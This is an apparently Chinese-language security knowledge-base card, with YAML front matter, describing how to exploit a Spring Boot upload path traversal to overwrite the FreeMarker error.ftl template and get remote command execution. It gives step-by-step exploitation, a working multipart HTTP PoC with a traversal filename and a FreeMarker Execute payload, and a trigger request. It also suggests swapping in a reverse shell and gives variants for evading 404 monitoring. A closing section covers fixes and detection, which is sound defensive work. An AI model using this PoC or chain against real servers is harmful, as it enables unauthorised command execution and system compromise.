---
id: web-generic-file-upload-springboot-freemarker-error-template-overwrite-rce
title: Spring Boot 前台文件上传路径穿越覆盖 FreeMarker error.ftl：访问不存在路由触发 404 错误模板渲染 RCE
type: scenario
domain: web
path: web/generic/file-upload
technique: springboot-upload-filename-traversal-freemarker-error-template-overwrite
tags:
- web
- file-upload
- path-traversal
- arbitrary-file-write
- freemarker
- ssti
- springboot
- java
- rce
- template
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1057
  verified_at: '2026-12-10T23:13:45+08:00'
  notes: 已对照原文与6张图核对：originalFilename未过滤../（图02调试显示trueFileName前缀other\202503\<时间戳>后原样拼接../../../1.txt）、穿越成功落盘（图03）、依赖spring-boot-starter-freemarker:2.3.1.RELEASE（图04）、templates下存在error.ftl（图05）、覆盖error.ftl为?new Execute后访问/aaa返回404并弹计算器（图06），与卡片一致。修正了原理中"FreeMarker默认unrestricted"的泛化表述（2.3.30+默认SAFER_RESOLVER，需springMacroRequestContext重置，见关联卡），已同步staging。原文2.3.1.RELEASE为目标环境依赖非受影响区间，未设affected_versions；无sources/source_url。
url: /docs/web/generic/file-upload/web-generic-file-upload-springboot-freemarker-error-template-overwrite-rce/
draft: false
kb_aliases:
- 覆盖 error.ftl getshell
- FreeMarker 模板覆盖 RCE
- originalFilename 路径穿越
- Spring 不能解析 JSP 的上传 getshell
- ?new Execute 模板 RCE
- bootplus 任意文件上传
---

## 一句话结论

当 Spring Boot 前台上传接口把 multipart 原始文件名直接拼进保存路径（未过滤 `../`，Windows 下还可混用 `\`）时，除普通任意文件写外，还可穿越覆盖 classpath 下的 FreeMarker 模板 `templates/error.ftl`，写入 `${"freemarker.template.utility.Execute"?new()("calc")}` 后访问任意不存在的路由触发 404 错误页渲染，即以应用权限执行命令——这是 Spring 项目不能解析 JSP 时文件上传 getshell 的替代路径。

## 原理

- **路径穿越写入**：上传代码把 `file.getOriginalFilename()` 交给 `getTrueFileName()` 拼成 `trueFileName`（案例为 `other\202503\<时间戳>` 前缀 + 原始文件名），随后 `FileUtils.getFile(uploadPath)` → `forceMkdirParent` → `transferTo`。Java `File` 只是路径拼接，`..` 在操作系统打开文件时才被解析，原始文件名中的 `../../../` 因此逐级上跳；`forceMkdirParent` 还会补建中间目录。Windows 下 `/` 与 `\` 都是分隔符，案例最终文件名混用两者：`/../../../../bootplus-master\src\main\resources\templates\error.ftl`。
- **为什么覆盖模板等于 RCE**：Spring Boot 默认 FreeMarker 模板加载路径是 `classpath:/templates/`；应用以源码/解压目录方式运行时（案例从 bootplus-master 项目源码启动），`src/main/resources/templates/error.ftl` 就是磁盘上的普通文件，被上传覆盖后立即生效。Spring Boot 的错误处理会把 404 等错误交给 `templates/error.ftl` 渲染，访问一个不存在的路由即可触发。
- **FreeMarker 执行**：`?new()` 可实例化 `freemarker.template.utility.Execute`，其 `exec` 方法以 Java 进程身份执行系统命令；案例环境直接成功（FreeMarker 2.3.30 之前默认 `UNRESTRICTED_RESOLVER`；2.3.30 起默认 `SAFER_RESOLVER` 会拦截 `Execute`，此时需按关联卡用 `springMacroRequestContext` 重置 resolver 再执行）；因此模板内容可控即可命令执行，无需再找文件包含或解析漏洞。
- **与 JSP 上传的区别**：Spring Boot 内嵌 Tomcat 不解析应用目录下的 JSP，直接传 jsp/jspx 无意义；而模板文件是框架自己从磁盘读取并求值的，覆盖后由业务请求自然触发，属于"写什么就执行什么"。
- **边界**：fat-jar 部署时 `classpath:/templates/` 在 jar 内部，磁盘写入无法覆盖（除非模板 loader 指向外部目录）；`SAFER_RESOLVER`/`ALLOWS_NOTHING_RESOLVER` 会拦截 `?new`（Spring 场景可借 `springMacroRequestContext` 重置 resolver，见关联卡）；应用进程对模板目录无写权限时链断。

## 触发条件

- 存在上传接口（前台或后台）将原始文件名直接拼接进保存路径，且未对 `..`、路径分隔符、绝对路径做规范化校验。
- 应用使用 FreeMarker（`spring-boot-starter-freemarker`），且以源码/解压目录运行，或模板 loader 指向可写磁盘目录；模板目录对应用进程可写。
- 存在可触发的模板渲染入口：最方便的是默认 `templates/error.ftl`（访问不存在路由即触发 404 错误页），也可覆盖 `index.ftl`、`login.ftl` 等业务模板。
- FreeMarker 未启用 `SAFER_RESOLVER`/`ALLOWS_NOTHING_RESOLVER`（2.3.30 之前默认 `UNRESTRICTED_RESOLVER`；2.3.30+ 默认 `SAFER_RESOLVER`，需借 `springMacroRequestContext` 重置，见关联卡）。

## 利用步骤

1. 确认上传接口与保存路径回显：正常上传后从响应/日志拿到落地路径，再用 `filename="../../../1.txt"` 验证 `../` 未被过滤（案例中 trueFileName 显示前缀后原样拼接了穿越路径，文件成功落在上级目录）。
2. 确定模板目录：源码运行时为 `src/main/resources/templates/`；从依赖（`spring-boot-starter-freemarker`）、目录结构与错误页推断 `error.ftl` 存在。
3. 构造覆盖请求：multipart 文件字段的 filename 设为指向 `templates/error.ftl` 的穿越路径（Windows 可混用 `\`），正文为 FreeMarker 命令执行表达式。
4. 访问任意不存在的路由（如 `/aaa`），Spring Boot 渲染被覆盖的 `error.ftl`，表达式执行（案例弹出计算器；实战换成反弹 shell/写文件）。
5. 若 `error.ftl` 路径不确定，可先覆盖 `index.ftl` 等确定会被访问的模板，或逐个尝试常见模板名。

## PoC

```http
POST /file/upload HTTP/1.1
Host: target:7878
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryNRCAxJ6FTDUcBwrC

------WebKitFormBoundaryNRCAxJ6FTDUcBwrC
Content-Disposition: form-data; name="file"; filename="/../../../../bootplus-master\src\main\resources\templates\error.ftl"
Content-Type: application/octet-stream

${"freemarker.template.utility.Execute"?new()("calc")}
------WebKitFormBoundaryNRCAxJ6FTDUcBwrC--
```

```text
# 触发：访问不存在的路由，Spring Boot 用被覆盖的 error.ftl 渲染 404 错误页
GET /aaa HTTP/1.1
Host: target:7878
# 响应为 404 错误页，同时执行 calc（实战替换为反弹 shell 命令）
```

## 变体与关联

- 变体：覆盖其他会被业务触发的模板（`index.ftl`、`login.ftl`、邮件模板等），规避对 404 的监控；Linux 下全部使用 `../`，无需反斜杠。
- 变体：模板引擎换成 Velocity/Thymeleaf/Beetl 时，把载荷换成对应引擎的表达式（Velocity 反射、Thymeleaf 表达式等），链路不变。
- 关联：[[web-generic-file-upload-fastcms-template-upload-filename-traversal]]（同为首个利用原语：原始文件名未过滤的路径穿越任意写）；[[web-generic-file-upload-traccar-path-traversal-template-overwrite-rce]]（同类的"穿越写 + 覆盖模板 + 业务触发 RCE"，产品与引擎不同）；[[web-generic-file-upload-smarty-tpl-overwrite-header-template-rce]]（PHP Smarty 模板覆盖）；[[web-generic-ssti-freemarker-writable-template-loader-path-audit]]（模板加载目录可写的审计视角）；[[web-java-framework-spring-freemarker-macro-context-resolver-reset]]（`?new` 被沙箱限制时的 resolver 重置绕过）。
- 边界：fat-jar 内嵌模板不可覆盖；模板目录只读、上传文件名被规范化、或 FreeMarker 沙箱拦截 `?new` 时失败。

## 检测与防御

- 修复：保存文件名不使用原始文件名，改用服务端生成的 UUID + 白名单后缀；对最终路径 `getCanonicalPath()` 做前缀校验，确保仍在允许目录内；拒绝含 `..`、`/`、`\`、绝对路径的文件名。
- 加固：模板目录与上传目录隔离且对应用进程只读；FreeMarker 设置 `TemplateClassResolver.SAFER_RESOLVER` 或 `ALLOWS_NOTHING_RESOLVER`；生产用 fat-jar 部署，避免 classpath 模板被磁盘写入覆盖。
- 检测：multipart 文件名含 `../`、`..\\`、混合分隔符或绝对路径；上传响应 200 但允许目录外出现新文件；`templates/` 目录文件哈希/时间戳异常变更；随后出现 404 请求与异常子进程（如 calc、bash、cmd）。
